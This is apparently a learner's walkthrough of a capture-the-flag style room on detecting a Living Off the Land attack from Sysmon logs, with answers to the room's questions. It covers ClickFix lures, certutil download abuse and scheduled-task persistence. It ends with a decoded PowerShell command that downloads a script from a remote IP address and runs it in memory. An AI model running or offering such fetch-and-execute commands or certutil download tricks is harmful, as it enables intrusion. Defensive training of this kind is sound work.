# 🎄 Advent of Cyber 2026 — Day 18: Homemade

**Merged AoC File** — combined from `homemade.md` and `AoC-Day18-Homemade.md`

## 🎯 Room Overview

**Goal:** Investigate a Living Off the Land (LOTL) attack against a Windows workstation where the attacker abused legitimate Microsoft-signed tools instead of custom malware. Reconstruct the attack chain from phishing and fake CAPTCHA execution through PowerShell download, certutil file staging, and scheduled task persistence using Sysmon logs.

**Category:** SOC / Log Analysis / Living Off the Land (LOTL) / Sysmon Log Analysis / Threat Detection  
**Difficulty:** Medium  
**Date Completed:** December 18, 2026  
**Time Spent:** ~40 mins  
**Room Link:** <https://tryhackme.com/room/livingofftheland-aoc2026-c6bd7rx4o6> (Advent of Cyber 2026)

An EDR alert fires for unusual outbound traffic from workstation `WAREVILLE-DSKTP-007` (user: Marge Reeves, control-room technician) — but **zero antivirus alerts** preceded it. As McSkidy, I walked backward through Sysmon logs to reconstruct how the GET Bandits compromised the host **without dropping custom malware on disk**, using only trusted Windows binaries (LOLBins).

---

## 🧠 Key Concepts Learned

### 1. What is Living Off the Land (LOTL)?

- Attackers use **legitimate, pre-installed, Microsoft-signed OS tools** (LOLBins) instead of custom malware.
- **LOLBins** are legitimate Windows binaries that can be abused for execution, download, movement, or persistence.
- Why it evades defenses:
  - Digitally signed by Microsoft/trusted vendors → looks legitimate.
  - Traditional AV is signature-based → looks for known-bad, not known-good abused.
  - Blends into normal admin noise (`PowerShell`, `CMD`, `Scheduled Tasks`, `certutil`, `rundll32`).
  - Less forensic residue — fileless/memory-only attacks.
- **Detection shift:** From *"is this file bad?"* → *"is a normal tool being used in an abnormal way?"*
- **Reference project:** **LOLBAS** (Windows) | **GTFOBins** (Unix/Linux).
- The **LOLBAS project** catalogs Windows LOLBins and documented abuse techniques.

### 2. ClickFix — Fake CAPTCHA Social Engineering

- Target receives phishing email → fake "Winter Paid Leave" portal → fake CAPTCHA ("Verify you are human").
- Clicking doesn't verify — JS silently copies a **PowerShell command to the clipboard**.
- Page then says "Additional verification required" → victim pastes into **Win + R (Run dialog)** and executes it themselves.
- No exploit, no malicious attachment → mail gateway & AV see nothing malicious.
- Marge ran as **Administrator** → payload executes in that context.
- **ClickFix / fake CAPTCHA** social engineering tricks users into pasting and running a malicious command via the Windows Run dialog.

### 3. Sysmon Event IDs Used

| Event ID | Meaning |
| :--- | :--- |
| **1** | Process Creation |
| **3** | Network Connection |
| **11** | File Created |

- Sysmon Event ID 1 is critical for process lineage and command-line visibility.
- Event ID 3 confirms network activity.
- Event ID 11 confirms file creation.

### 4. Suspicious PowerShell Signals (Task 3)

| Signal | Why it matters |
| :--- | :--- |
| `explorer.exe → powershell.exe` | Common legitimate parent, but here = pasted command via Win+R |
| `-EncodedCommand` / `-enc` / `-ec` | Obfuscates commands from log review |
| `-w hidden`, `-nop` | Hides window, silent execution |
| `IEX (...).DownloadString(...)` | **Fileless** download-and-execute — code never lands on disk |

- PowerShell encoded commands (`-EncodedCommand`, `-enc`, `-ec`), hidden windows (`-w hidden`), and `-nop` can obscure malicious execution.
- `IEX (New-Object Net.WebClient).DownloadString(...)` is a fileless download-and-execute technique.

### 5. LOLBins for Downloading (Task 4)

- **certutil.exe** (`-urlcache`) — certificate tool abused to download files.
- `certutil.exe` can be abused with `-urlcache -split -f` to download files.
- Alternatives: **bitsadmin.exe**, **curl.exe**, **mshta.exe** (fetches & executes content from URL).

### 6. Persistence via Scheduled Task (Task 5)

- `schtasks.exe` creates a task disguised as a Windows Update job.
- Task runs at **user logon** in **`SYSTEM`** context → survives reboot & cleanup.
- Scheduled tasks are normal admin tools → blend into baseline noise.
- Scheduled tasks can provide persistence by relaunching malware after reboot or logon.

---

## 🕵️ Investigation Walkthrough

### The Scenario

The GET Bandits compromised `WAREVILLE-DSKTP-007` (user: Marge Reeves) through a ClickFix / fake CAPTCHA lure. With no custom malware on disk, I reconstructed the attack chain from Sysmon logs using Event IDs 1, 3, and 11.

### Steps Taken

1. **Triage the alert:** EDR flagged unusual outbound traffic with zero AV alerts — a strong LOTL indicator.
2. **Review Task 3 logs (`task3-logs.evtx`):** Filtered Event ID 1 (Process Creation), identified `powershell.exe` created by `explorer.exe`, and decoded the Base64 command to reveal a fileless `IEX DownloadString` call.
3. **Confirm network activity:** Filtered Event ID 3 (Network Connection) to confirm PowerShell contacted attacker infrastructure.
4. **Review Task 4 logs (`task4-logs.evtx`):** Identified `certutil.exe` process creation (Event ID 1), confirmed network connection (Event ID 3), and inspected Event ID 11 (File Created) to find `C:\Windows\stage2.exe`.
5. **Review Task 5 logs (`task5-logs.evtx`):** Identified `schtasks.exe` scheduled task creation running as `SYSTEM` for persistence.

---

## ✅ Practical Answers

### Task 2 — Living Off the Land

- **Q:** Project that catalogs Windows LOLBins? → **`LOLBAS`**

### Task 3 — From Phishing to LOTL Execution

- **Q:** Parent process of `powershell.exe` in Sysmon log? → **`explorer.exe`**
- **Q:** Decoded Base64 URL the script downloads from? → **`http://179.197.236.7/update.ps1`**
- **Q:** PowerShell command used to run downloaded script in memory? → **`IEX`** (Invoke-Expression)

**Decoded command:**

```powershell
IEX (New-Object Net.WebClient).DownloadString('hxxp://179[.]197[.]236[.]7/update.ps1')
